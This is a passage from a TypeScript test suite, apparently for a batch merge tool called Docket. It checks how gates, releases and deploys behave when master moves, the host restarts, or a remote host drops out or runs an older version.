    const w = world()
    let once = true
    w.setOutcome((o) => {
      if (o.step === 'gate' && once) {
        once = false
        // From outside the queue: a commit made on master by hand while the gate runs.
        writeFileSync(join(dir, 'b.txt'), 'two\n')
        git(dir, 'add', '.')
        git(dir, 'commit', '-q', '-m', 'by hand')
      }
      return {}
    })
    const b = w.make({ ...reads, gateTree: async (_cwd, sha) => (await realTreeAt(dir, tree, sha), tree) })
    b.landed(w.landed('a'))
    const out = await gateReport(w, b)
    const head = git(dir, 'rev-parse', 'HEAD')
    expect(out.status).toBe('done')
    expect(w.runs.map((r) => [r.step, r.expect])).toEqual([['gate', undefined], ['gate', undefined], ['release', head]])
    expect(out.text).toContain('(the gate went again once: master moved after it)')
  })

  it("the release after the gate is handed the gate's own checkout, so it reads the typecheck it ran there (R4-S7)", async () => {
    const { dir, git, reads } = scratch()
    const tree = join(dir, '..', 'trees', 'batch-gate')
    const w = world()
    const b = w.make({ ...reads, gateTree: async (_cwd, sha) => (await realTreeAt(dir, tree, sha), tree) })
    b.landed(w.landed('a'))
    const head = git(dir, 'rev-parse', 'HEAD')
    const out = await gateReport(w, b)
    expect(out.status).toBe('done')
    expect(w.runs.map((r) => [r.step, r.cwd, r.expect, r.greenFrom])).toEqual([
      ['gate', tree, undefined, undefined],
      ['release', '/repo', head, tree]
    ])
  })

  it("a gate judges the commit's own files: an edit nobody committed in the shared checkout cannot pass a commit that fails (R3-S9)", async () => {
    const { dir, git, reads } = scratch()
    // The commit says bad; the shared checkout holds an uncommitted edit that says good.
    writeFileSync(join(dir, 'verdict.txt'), 'bad\n')
    git(dir, 'add', '.')
    git(dir, 'commit', '-q', '-m', 'a failing commit')
    const head = git(dir, 'rev-parse', 'HEAD')
    writeFileSync(join(dir, 'verdict.txt'), 'good\n')
    const tree = join(dir, '..', 'trees', 'batch-gate')
    const ranIn: string[] = []
    const w = world()
    // The gate reads a tracked file of the checkout it runs in, as typecheck reads the sources.
    w.setOutcome((o) => {
      ranIn.push(o.cwd)
      return readFileSync(join(o.cwd, 'verdict.txt'), 'utf8').trim() === 'good' ? {} : { ok: false, log: '✗ typecheck 3s failed' }
    })
    const b = w.make({ ...reads, gateTree: async (_cwd, sha) => (await realTreeAt(dir, tree, sha), tree) })
    b.landed(w.landed('a'))
    const out = await gateReport(w, b, { release: false })
    expect(ranIn).toEqual([tree])
    expect(out.status).toBe('failed')
    expect(out.text).toMatch(new RegExp(`^FAILED on ${head.slice(0, 10)}`))
    // The shared checkout keeps its edit: the gate never touched it.
    expect(readFileSync(join(dir, 'verdict.txt'), 'utf8')).toBe('good\n')
  })
})

describe('Batches: the host closing under the end\'s held merges (R2-O1)', () => {
  it('a landing stopped by the close is no failed merge: nothing is told, the land step stays running, and the next boot lands them', async () => {
    const C = (n: number) => String(n).repeat(40)
    const holdOf = (id: string, n: number) => ({ cwd: `/wt-${id}`, branch: `feat-${id}`, target: 'master', push: true, subjects: [`${id}: did it`], head: C(n) })
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' }), meta('b', { masterId: 'm' })] })
    const tried: string[] = []
    // MergeReviews closed first (index.ts), the engine still live for a moment: each held landing is refused as shutting down.
    const b = w.make({ landHeld: async (_t, h) => (tried.push(h.branch), Promise.reject(new ShuttingDownFor(`this host is shutting down, so the landing of ${h.branch} stopped where it stood`))) })
    b.setRules('m', { land: 'all-at-once' })
    b.hold(w.sessions.get('a')!, holdOf('a', 1))
    b.hold(w.sessions.get('b')!, holdOf('b', 2))
    await b.review('m')
    expect(tried).toEqual(['feat-a'])
    expect(w.reports).toEqual([])
    expect(steps(b.get('m')).land[0]).toBe('running')
    expect(b.get('m').held).toEqual(['a', 'b'])
    b.dispose()
    // The next boot: the end runs again over the same holds.
    const landed: string[] = []
    const b2 = w.make({ landHeld: async (_t, h) => (landed.push(h.branch), { sha: h.head, merged: true, pushed: true, rebased: false }) })
    await b2.resumeAfterBoot()
    await until(() => w.runs.length === 2)
    expect(landed).toEqual(['feat-a', 'feat-b'])
    expect(b2.get('m').landed).toEqual(['a', 'b'])
  })
})

describe('Batches: a far landing while batch_gate\'s gate runs (R2-O3)', () => {
  it('the release gives way: nothing is tagged, and the report says to call batch_gate again', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    let b!: Batches
    w.setOutcome((o) => {
      // The Mac's thread lands (and pushes to origin) while the box's gate runs.
      if (o.step === 'gate') b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far', target: 'master', subjects: ['x1: far'], sha: 'feedface' })
      return {}
    })
    b = w.make({ remote: fakeRemote([far('x1', { status: 'running' })]) })
    b.landed(w.landed('a'))
    const out = await gateAndReport(w, b)
    expect(w.runs.map((r) => r.step)).toEqual(['gate'])
    expect(out.status).toBe('failed')
    expect(out.text).toContain('but a thread on another host landed while it ran, and this checkout does not have it: nothing was tagged. Call batch_gate again.')
    expect(steps(b.get('m')).release).toEqual(['pending', ''])
  })
})

describe('Batches: a deploy of the branch names the commit the batch released (R2-S3)', () => {
  const RELEASED = 'c0ffee0000000000000000000000000000000000'
  it('the request carries the released head; a box whose log says it built another commit fails the step, and nothing after it runs', async () => {
    const w = world()
    const asked: (string | undefined)[] = []
    const b = w.make({ deploy: { ...w.deploy, deploy: (ref: string, id?: string, commit?: string) => (asked.push(commit), w.deploy.deploy(ref, id)) } })
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy], then: 'archive-children' })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await until(() => w.deploy.requested.length === 1)
    await flush()
    expect(asked).toEqual([RELEASED])
    // An older runner took no commit: master had moved, and box-update built that.
    const other = 'b'.repeat(40)
    w.deploy.line(`SOURCE: clone of master at ${other}`)
    w.deploy.exit(0)
    await flush()
    expect(steps(b.get('m')).deploy).toEqual(['failed', `built ${other.slice(0, 10)}, not the released ${RELEASED.slice(0, 10)}; bash scripts/box/apply.sh --from 85 --through 87 binds it`])
    expect(w.reports.at(-1)?.text).toContain(`The box deploy of master built ${other.slice(0, 10)}, not ${RELEASED.slice(0, 10)}, the commit this batch released`)
    // It names the one thing that ends this: the helpers' reapply (R3-O2).
    expect(w.reports.at(-1)?.text).toContain("The box's updater is older than the commit check; until `bash scripts/box/apply.sh --from 85 --through 87` is run on it as root, a deploy can pick up a commit pushed after the release.")
    expect(w.sessions.get('a')?.archived).toBeFalsy()
  })

  it('a tag names its commit already: a deploy of v1.0.N carries none', async () => {
    const w = world()
    const asked: (string | undefined)[] = []
    const b = w.make({ deploy: { ...w.deploy, deploy: (ref: string, id?: string, commit?: string) => (asked.push(commit), w.deploy.deploy(ref, id)) } })
    b.setRules('m', { steps: FIVE })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await until(() => w.publish.calls.length === 1)
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    await until(() => w.deploy.requested.length === 1)
    expect(w.deploy.requested).toEqual(['v1.0.277'])
    expect(asked).toEqual([undefined])
  })
})

describe('Batches: two restart windows (R2-S12, R2-O4)', () => {
  it('a restart while batch_gate takes origin in, before any step began: the master is told once, and the mark goes with it', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const b = w.make({ remote: fakeRemote([far('x1', { status: 'running' })]), fetchFastForward: () => new Promise(() => {}) })
    b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far', target: 'master', subjects: ['x1: far'], sha: 'feedface' })
    await b.gate(w.sessions.get('m')!)
    await flush()
    expect(JSON.parse(w.store.getSetting('batch:m')!).gateCall).toBe('started')
    b.dispose()
    const b2 = w.make()
    await b2.resumeAfterBoot()
    expect(w.reports.at(-1)?.text).toContain('Your batch_gate run was cut off by a restart before its gate began, and nothing ran. Call batch_gate again.')
    expect(JSON.parse(w.store.getSetting('batch:m')!).gateCall).toBeUndefined()
    // A later restart that cuts one of the end's own steps is not told to call batch_gate (R2-O4).
    const n = w.reports.length
    b2.dispose()
    const b3 = w.make()
    await b3.resumeAfterBoot()
    expect(w.reports.length).toBe(n)
  })

  it('a batch_gate step lost to a restart is told once with its own words, and a later lost end step gets the end\'s', async () => {
    const w = world()
    let hang = (): void => {}
    const b = w.make({ runGate: () => new Promise((r) => (hang = () => r({ ok: true, log: '', ms: 1, exitCode: 0 }))) })
    b.landed(w.landed('a'))
    await b.gate(w.sessions.get('m')!)
    await until(() => steps(b.get('m')).gate[1] === 'running')
    b.dispose()
    hang()
    const b2 = w.make()
    await b2.resumeAfterBoot()
    expect(w.reports.at(-1)?.text).toContain('It was your batch_gate run: call batch_gate again.')
    expect(JSON.parse(w.store.getSetting('batch:m')!).gateCall).toBeUndefined()
  })

  it("a hard stop after deploy_watch's report and before its watch is cleared: the boot gives the same report, which leaves one", async () => {
    const w = world()
    w.deploy.set({ phase: 'running', target: 'master', id: 'A' })
    let die = false
    const store = {
      ...w.store,
      setSetting: (k: string, v: string | null) => {
        // The process dies as it would clear the watch: the row keeps it.
        if (die && k === 'batch:m' && v && JSON.parse(v).deployWatch === null) return
        w.store.setSetting(k, v)
      }
    }
    const b = w.make({ store })
    await b.deployWatchTool(w.sessions.get('m')!)
    die = true
    w.deploy.exit(0)
    await flush()
    expect(w.reports.filter((r) => r.text.includes('The box deploy of master passed'))).toHaveLength(1)
    b.dispose()
    const b2 = w.make()
    await b2.resumeAfterBoot()
    await flush()
    expect(w.reports.filter((r) => r.text.includes('The box deploy of master'))).toHaveLength(1)
    expect(JSON.parse(w.store.getSetting('batch:m')!).deployWatch).toBeNull()
    // Under the master's own id, as every batch report, so the transcript shows it as the batch's (R3-O3).
    expect(new Set(w.agentIds)).toEqual(new Set(['m']))
  })
})

describe('Batches: the end and a far host that runs an older Docket (R2-S7, R2-O7)', () => {
  it('archive-children archives a far thread only on a host that knows the at-rest archive; an older one is left, and the report says so', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' }), far('x2', { status: 'idle', hostProtocol: 0 })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.setRules('m', { then: 'archive-children' })
    b.landed(w.landed('a'))
    await b.review('m')
    await until(() => w.reports.some((r) => r.text.includes('The batch is done')))
    expect(remote.acts.filter((x) => x.action === 'archive')).toEqual([{ action: 'archive', ids: [`${MACID}:x1`], opts: { atRest: true } }])
    const text = w.reports.at(-1)!.text
    expect(text).not.toMatch(/done threads? (is|are) archived/)
    expect(text).toContain('On a host that runs an older Docket, which cannot say whether a landing still runs there or archive only at rest: "Far x2" on Landon Mac, left as it is; a landing made there later reopens the batch.')
  })

  it('nothing archived: the report counts no archive ("The 0 done threads")', async () => {
    const w = world({ children: [meta('m')] })
    const remote = fakeRemote([far('x2', { status: 'idle', hostProtocol: 0 })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.setRules('m', { then: 'archive-children', steps: [S.land] })
    await b.review('m')
    await until(() => w.reports.some((r) => r.text.includes('The batch is done')))
    const text = w.reports.at(-1)!.text
    expect(text).not.toMatch(/done threads? (is|are) archived/)
    expect(remote.acts.filter((x) => x.action === 'archive')).toEqual([])
  })
})

describe("Batches: the end's last word waits for a far thread still landing (R6-S3)", () => {
  const setup = (then?: 'archive-children') => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.setRules('m', { steps: [S.land, S.gate, S.release], ...(then ? { then } : {}) })
    return { w, remote, b }
  }
  const done = (w: ReturnType<typeof world>) => w.reports.filter((r) => r.text.includes('The batch is done'))

  for (const then of [undefined, 'archive-children'] as const) {
    it(`a far thread that starts a landing while the release runs: the read finds it, and the batch is done only after it ends (${then ?? 'notify-only'})`, async () => {
      const { w, remote, b } = setup(then)
      // The master's follow-up reaches x1 during the release; x1 calls merge_branch on its host.
      w.setOutcome((o) => (o.step === 'release' ? ((remote.records[0].landing = true), {}) : {}))
      b.landed(w.landed('a'))
      await b.review('m')
      await until(() => w.runs.length === 2)
      await flush()
      expect(done(w)).toEqual([])
      expect(b.get('m').finishedAt).toBeNull()
      // The host watch looks again while it lands: still owed, with the queue free.
      expect(b.checkHosts()).toEqual(['m'])
      await flush()
      expect(done(w)).toEqual([])
      // Its landing ends without a landing (refused there): the next look says the batch is done, once.
      remote.records[0].landing = false
      expect(b.checkHosts()).toEqual(['m'])
      await until(() => done(w).length === 1)
      expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
      await flush()
      expect(b.checkHosts()).toEqual([])
      expect(done(w)).toHaveLength(1)
    })
  }

  it('archive-children: an archive at rest refused because the thread started again after the read keeps the last word owed', async () => {
    const { w, remote, b } = setup('archive-children')
    b.landed(w.landed('a'))
    // The read finds x1 idle; by the time the archive reaches its host, a landing there has begun.
    const act = remote.act
    let once = true
    remote.act = async (...args: Parameters<typeof act>) => {
      if (once && args[1] === 'archive') {
        once = false
        remote.records[0].status = 'running'
      }
      return act(...args)
    }
    await b.review('m')
    await until(() => remote.acts.some((x) => x.action === 'archive'))
    await flush()
    expect(done(w)).toEqual([])
    // A minute on, it still works there and has not called merge_branch: the read sees it running, and the word
    // stays owed (R8-S2).
    expect(b.checkHosts()).toEqual(['m'])
    await flush()
    expect(done(w)).toEqual([])
    expect(b.get('m').finishedAt).toBeNull()
    expect(b.open('m')).toBe(true)
    remote.records[0].status = 'idle'
    expect(b.checkHosts()).toEqual(['m'])
    await until(() => done(w).length === 1)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    // a archived on the first pass, x1 on the second; the report gives no count.
    expect(done(w)[0].text).not.toMatch(/done threads? (is|are) archived/)
  })

  it('notify-only: the last word\'s read finds a far thread at work again (a follow-up reached it during the release): not done until it settles (R8-S2)', async () => {
    const { w, remote, b } = setup()
    w.setOutcome((o) => (o.step === 'release' ? ((remote.records[0].status = 'running'), {}) : {}))
    b.landed(w.landed('a'))
    await b.review('m')
    await until(() => w.runs.length === 2)
    await flush()
    expect(done(w)).toEqual([])
    expect(b.get('m').finishedAt).toBeNull()
    expect(b.checkHosts()).toEqual(['m'])
    await flush()
    expect(done(w)).toEqual([])
    remote.records[0].status = 'idle'
    expect(b.checkHosts()).toEqual(['m'])
    await until(() => done(w).length === 1)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('archive-children: a far archive that fails for another reason (a timeout) keeps the word owed, and the log says that reason, not "at work again" (R7-O3)', async () => {
    const { w, remote, b } = setup('archive-children')
    const act = remote.act
    let once = true
    remote.act = async (...args: Parameters<typeof act>) => {
      if (once && args[1] === 'archive') {
        once = false
        return { succeeded: [], failed: [{ sessionId: `${MACID}:x1`, error: 'the host did not answer in 10s' }], away: [] }
      }
      return act(...args)
    }
    b.landed(w.landed('a'))
    await b.review('m')
    await until(() => !once)
    await flush()
    expect(done(w)).toEqual([])
    const log = b.get('m').steps[0].log.join('\n')
    expect(log).toContain('"Far x1" on Landon Mac could not be archived (the host did not answer in 10s)')
    expect(log).not.toContain('is at work again')
    // The same reason reaches the master, once: the steps ran, and the archive its host did not take (R11-S3).
    const told = w.reports.filter((r) => r.status === 'blocked')
    expect(told).toHaveLength(1)
    expect(told[0].text).toContain(
      `The batch's steps have run (gate and release passed); its last word waits until the batch's remaining threads are done: batch thread "Far x1" (${MACID}:x1) on Landon Mac could not be archived (the host did not answer in 10s). The archive is tried again at the next look`
    )
    await b.review('m')
    await flush()
    expect(w.reports.filter((r) => r.status === 'blocked')).toHaveLength(1)
  })

  it('while a thread here holds the last word, a review reads no other host and leaves the row as it is (R11-O3)', async () => {
    const { w, remote, b } = setup()
    w.set('b', { status: 'idle' })
    w.setOutcome((o) => (o.step === 'release' ? (w.sessions.set('a', { ...w.sessions.get('a')!, status: 'running' }), {}) : {}))
    b.landed(w.landed('a'))
    await b.review('m')
    await until(() => w.runs.length === 2)
    await flush()
    expect(b.open('m')).toBe(true)
    let reads = 0
    remote.onRefresh = () => void reads++
    const saved = () => w.store.getSetting('batch:m')
    const before = saved()
    // a's turn opens and closes provider requests: each change brings a review.
    for (let i = 0; i < 3; i++) await b.review('m')
    await flush()
    expect(reads).toBe(0)
    expect(saved()).toBe(before)
    w.sessions.set('a', { ...w.sessions.get('a')!, status: 'idle' })
    await b.review('m')
    await until(() => done(w).length === 1)
  })

  it("its host out of reach at the last word (the link dropped during the release): the batch is not called done until it answers", async () => {
    const { w, remote, b } = setup()
    w.setOutcome((o) => (o.step === 'release' ? (remote.down([MACID]), {}) : {}))
    b.landed(w.landed('a'))
    await b.review('m')
    await until(() => w.runs.length === 2)
    await flush()
    expect(done(w)).toEqual([])
    // The watch reads the host again while it is still out: the master hears the steps have run, and what waits.
    expect(b.checkHosts()).toEqual(['m'])
    await flush()
    const waits = w.reports.filter((r) => r.status === 'blocked')
    expect(waits).toHaveLength(1)
    expect(waits[0].text).toContain(
      `The batch's steps have run (gate and release passed); its last word waits until the batch's remaining threads are done: batch thread "Far x1" (${MACID}:x1) on Landon Mac is out of reach`
    )
    expect(waits[0].text).toContain('take the thread out with archive_threads: it leaves the batch here.')
    expect(waits[0].text).not.toContain('is archived on its host')
    expect(waits[0].text).not.toContain("The batch's steps run once")
    expect(waits[0].text).not.toContain('called done once that host answers')
    // While the word is owed the batch is open, and unfinished: a successor keeps this master (R8-S1).
    expect(b.open('m')).toBe(true)
    expect(b.unfinished('m')).toBe(true)
    // The host answers, and its thread took a follow-up while it was away: still working, the word stays owed (R9-S2).
    remote.records[0].status = 'running'
    remote.down([])
    expect(b.checkHosts()).toEqual(['m'])
    await flush()
    expect(done(w)).toEqual([])
    expect(b.open('m')).toBe(true)
    // That follow-up fails: the master hears the steps have run and what the last word waits for, never that the
    // steps will run.
    remote.records[0].status = 'error'
    await b.review('m')
    const failed = w.reports.filter((r) => r.status === 'blocked').at(-1)!
    expect(failed.text).toContain(`The batch's steps have run (gate and release passed); its last word waits until the batch's remaining threads are done: batch thread "Far x1" (${MACID}:x1) on Landon Mac`)
    expect(failed.text).toContain('take it out of the batch (archive_threads)')
    expect(failed.text).not.toContain("the batch's steps run once")
    // It is put right and settles: the last word, once; the steps ran once.
    remote.records[0].status = 'idle'
    expect(b.checkHosts()).toEqual(['m'])
    await until(() => done(w).length === 1)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.open('m')).toBe(false)
    expect(b.unfinished('m')).toBe(false)
    await flush()
    expect(b.checkHosts()).toEqual([])
    expect(done(w)).toHaveLength(1)
  })

  it('an older host out of reach at the last word holds it too: its stale idle is no answer; back running, then settled, the batch is done once (R10-S1)', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle', hostProtocol: 0 })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    // His follow-up reaches x1 on the older Mac, and the link drops before the last word's read.
    w.setOutcome((o) => (o.step === 'release' ? (remote.down([MACID]), {}) : {}))
    b.landed(w.landed('a'))
    await b.review('m')
    await until(() => w.runs.length === 2)
    await flush()
    expect(done(w)).toEqual([])
    expect(b.open('m')).toBe(true)
    // Back, and its read says it works: still owed.
    remote.records[0].status = 'running'
    remote.down([])
    expect(b.checkHosts()).toEqual(['m'])
    await flush()
    expect(done(w)).toEqual([])
    // It settles: the older host's idle is an answer now, and the batch is done once.
    remote.records[0].status = 'idle'
    expect(b.checkHosts()).toEqual(['m'])
    await until(() => done(w).length === 1)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  for (const then of [undefined, 'archive-children'] as const) {
    it(`a far thread whose follow-up failed during the release settles idle with its failure: not done, the master told, and kept (R11-S1, ${then ?? 'notify-only'})`, async () => {
      const { w, remote, b } = setup(then)
      // It finished a turn before; his follow-up during the release fails on its host, and it settles idle.
      w.setOutcome((o) => (o.step === 'release' ? (Object.assign(remote.records[0], { status: 'idle', failed: true }), {}) : {}))
      b.landed(w.landed('a'))
      await b.review('m')
      await until(() => w.runs.length === 2)
      await flush()
      expect(done(w)).toEqual([])
      expect(b.open('m')).toBe(true)
      expect(remote.acts.filter((x) => x.action === 'archive')).toEqual([])
      const told = w.reports.filter((r) => r.status === 'blocked').at(-1)!
      expect(told.text).toContain(`The batch's steps have run (gate and release passed); its last word waits until the batch's remaining threads are done: batch thread "Far x1" (${MACID}:x1) on Landon Mac failed`)
      // Put right: a turn that ends cleanly; the next look says the batch is done, once.
      remote.records[0].failed = false
      expect(b.checkHosts()).toEqual(['m'])
      await until(() => done(w).length === 1)
      expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    })
  }

  it('a restart while the last word is owed (the batch\'s own deploy) with the far link not back yet: no outage is told on that first failed read, and the batch is done once when the host answers (R11-O1)', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const deps = { remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) }
    const b = w.make(deps)
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    b.landed(w.landed('a'))
    await b.review('m')
    await until(() => w.deploy.requested.length === 1)
    // The deploy restarts this host's process; the Mac's link to it is not back when the new one boots.
    b.dispose()
    w.deploy.set({ phase: 'done', exit: 0, target: 'master' })
    remote.down([MACID])
    const b2 = w.make(deps)
    await b2.resumeAfterBoot()
    await until(() => steps(b2.get('m')).deploy[0] === 'passed')
    await flush()
    expect(w.reports.filter((r) => r.status === 'blocked')).toEqual([])
    expect(b2.open('m')).toBe(true)
    // A minute on, the Mac answers: the batch is done, once, and no outage was ever told.
    remote.down([])
    expect(b2.checkHosts()).toEqual(['m'])
    await until(() => done(w).length === 1)
    expect(w.reports.filter((r) => r.status === 'blocked')).toEqual([])
    b2.dispose()
  })

  it('a far landing whose receipt comes in during the owed pass: the batch looks at it at once, and gates and releases it (R7-O1)', async () => {
    const { w, remote, b } = setup()
    w.setOutcome((o) => (o.step === 'release' && w.runs.length === 2 ? ((remote.records[0].landing = true), {}) : {}))
    b.landed(w.landed('a'))
    await b.review('m')
    await until(() => w.runs.length === 2)
    await flush()
    expect(done(w)).toEqual([])
    // The minute's look goes straight to the owed pass, which reads the host: the landing has ended there, and its
    // receipt comes in while that read is out, with the end's guard held.
    let reads = 0
    remote.onRefresh = () => {
      if (++reads !== 1) return
      remote.records[0].landing = false
      remote.records[0].status = 'idle'
      b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far-branch', target: 'master', subjects: ['x1: far work'], sha: 'abc' })
    }
    expect(b.checkHosts()).toEqual(['m'])
    await until(() => w.runs.length === 4)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
    await until(() => done(w).length === 1)
    expect(b.get('m').landed).toContain(`${MACID}:x1`)
  })
})

describe('Batches: a far hold is provisional until its host confirms it (R2-S9)', () => {
  const SHA = 'beef000000000000000000000000000000000000'
  const ask = (extra: Record<string, unknown> = {}) => ({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'hold' as 'hold' | 'ask' | 'confirm', branch: 'far-branch', target: 'master', subjects: ['x1: far'], sha: SHA, holdId: 'H1', ...extra })
  const setup = () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const fromOrigin: string[] = []
    const b = w.make({
      remote: fakeRemote([far('x1', { status: 'idle' })]),
      mergeFromOrigin: async (_cwd, branch) => (fromOrigin.push(branch), { sha: SHA, merged: true, pushed: true }),
      fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false })
    })
    b.setRules('m', { land: 'all-at-once' })
    b.landed(w.landed('a'))
    return { w, b, fromOrigin }
  }

  it('its answer lost and his Stop before the confirm: the end merges nothing of it and waits; the owed withdrawal takes it away, and the end runs without it', async () => {
    const { w, b, fromOrigin } = setup()
    expect(b.remoteLanding(ask())).toEqual({ hold: true })
    // Asked again (its answer was lost): the same hold, still provisional.
    expect(b.remoteLanding(ask())).toEqual({ hold: true })
    await b.review('m')
    expect(fromOrigin).toEqual([])
    expect(w.runs).toEqual([])
    expect(b.get('m').done).toEqual(['a'])
    // The withdrawal its host kept, sent once the link is back.
    expect(b.remoteLanding(ask({ withdraw: true }))).toEqual({ hold: false })
    await until(() => w.runs.length === 2)
    expect(fromOrigin).toEqual([])
    expect(b.get('m').held).toEqual([])
  })

  it('confirmed: the hold stands and the end merges it; a confirm or withdraw of another landing id touches nothing', async () => {
    const { w, b, fromOrigin } = setup()
    b.remoteLanding(ask())
    expect(b.remoteLanding(ask({ holdId: 'OTHER', withdraw: true }))).toEqual({ hold: true })
    expect(b.remoteLanding(ask({ holdId: 'OTHER', phase: 'confirm' }))).toEqual({ hold: false })
    expect(b.remoteLanding(ask({ phase: 'confirm' }))).toEqual({ hold: true })
    await until(() => w.runs.length === 2)
    expect(fromOrigin).toEqual(['far-branch'])
  })

  it('a host that sends no landing id (older) holds as before: not provisional', async () => {
    const { w, b, fromOrigin } = setup()
    b.remoteLanding(ask({ holdId: undefined, phase: 'ask' }))
    await b.review('m')
    await until(() => w.runs.length === 2)
    expect(fromOrigin).toEqual(['far-branch'])
  })
})

describe('Batches: the board\'s Archive names what was only taken out of the batch (R2-O6)', () => {
  it('a far thread whose host is out of reach is in succeeded (the board skips it) and in away (the board says it)', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    remote.down([MACID])
    const b = w.make({ remote })
    const done = await b.archive('m', 'done')
    expect(done.succeeded).toEqual(['a', `${MACID}:x1`])
    expect(done.away).toEqual([`${MACID}:x1`])
  })
})

describe('Batches: the deploy builds the commit the release pushed, named by the release (R3-S1)', () => {
  const RELEASED = 'a'.repeat(40)
  const setup = (heads: () => string, log?: string) => {
    const w = world()
    const asked: (string | undefined)[] = []
    w.setOutcome((o) => (o.step === 'release' ? { log: log ?? `pushed master at ${RELEASED} and release-277 to origin\nreleased v277 (tag release-277, package.json 1.0.277)` } : {}))
    const b = w.make({ revParse: async () => heads(), deploy: { ...w.deploy, deploy: (ref: string, id?: string, commit?: string) => (asked.push(commit), w.deploy.deploy(ref, id)) } })
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    return { w, b, asked }
  }

  it('the deploy carries the commit the release named', async () => {
    let head = 'c0ffee0000000000000000000000000000000000'
    const { w, asked } = setup(() => head)
    // The gate's head, then (after the release) the branch at the release commit.
    w.setOutcome((o) => {
      if (o.step === 'release') {
        head = RELEASED
        return { log: `pushed master at ${RELEASED} and release-277 to origin\nreleased v277 (tag release-277, package.json 1.0.277)` }
      }
      return {}
    })
    await until(() => w.deploy.requested.length === 1)
    expect(asked).toEqual([RELEASED])
  })

  it('another batch lands between the release and the deploy: nothing is deployed, and the branch never supplies the commit', async () => {
    let head = 'c0ffee0000000000000000000000000000000000'
    const { w, asked, b } = setup(() => head)
    w.setOutcome((o) => {
      if (o.step === 'release') {
        // The release pushes A; another batch's landing moves master to B before the deploy reads it.
        head = 'b'.repeat(40)
        return { log: `pushed master at ${RELEASED} and release-277 to origin\nreleased v277 (tag release-277, package.json 1.0.277)` }
      }
      return {}
    })
    await until(() => w.reports.length > 0)
    expect(w.deploy.requested).toEqual([])
    expect(asked).toEqual([])
    // The deploy sent the gate and the release round again on the moved branch, twice (`MOVED_ROUNDS`); each release
    // still named the same commit, so the rounds ran out and the deploy stopped.
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release', 'gate', 'release'])
    expect(steps(b.get('m')).deploy[0]).toBe('failed')
    expect(w.reports.at(-1)?.text).toContain(`master moved since the release (it is at bbbbbbbbbb, the release pushed ${RELEASED.slice(0, 10)})`)
  })

  it("the branch moved after the release: the deploy's round gates and releases the new head, and deploys the commit that release pushed (R5-O2)", async () => {
    const MOVED = 'b'.repeat(40)
    const SECOND = 'd'.repeat(40)
    let head = 'c0ffee0000000000000000000000000000000000'
    let releases = 0
    const { w, asked } = setup(() => head)
    w.setOutcome((o) => {
      if (o.step !== 'release') return {}
      // The first release pushes A, and a landing behind it moves master on; the round's release pushes what it left.
      const pushed = ++releases === 1 ? RELEASED : SECOND
      head = releases === 1 ? MOVED : SECOND
      return { log: `pushed master at ${pushed} and release-${276 + releases} to origin\nreleased v${276 + releases} (tag release-${276 + releases}, package.json 1.0.${276 + releases})` }
    })
    await until(() => w.deploy.requested.length === 1)
    expect(w.runs.map((r) => [r.step, r.expect])).toEqual([
      ['gate', undefined],
      ['release', 'c0ffee0000000000000000000000000000000000'],
      ['gate', undefined],
      ['release', MOVED]
    ])
    expect(asked).toEqual([SECOND])
  })

  it('a step written between the release and the deploy: no round (it would run that step again); the deploy stops and says why (R5-O2)', async () => {
    const w = world()
    const asked: (string | undefined)[] = []
    let head = 'c0ffee0000000000000000000000000000000000'
    w.setOutcome((o) => (o.step === 'release' ? ((head = 'b'.repeat(40)), { log: `pushed master at ${RELEASED} and release-277 to origin\nreleased v277 (tag release-277, package.json 1.0.277)` }) : {}))
    const notes: string[] = []
    const b = w.make({
      revParse: async () => head,
      shell: (run, cwd, onLine) => (notes.push(run), sh(run, cwd, onLine)),
      deploy: { ...w.deploy, deploy: (ref: string, id?: string, commit?: string) => (asked.push(commit), w.deploy.deploy(ref, id)) }
    })
    b.setRules('m', { steps: [S.land, S.gate, S.release, shell('note', 'true'), S.deploy] })
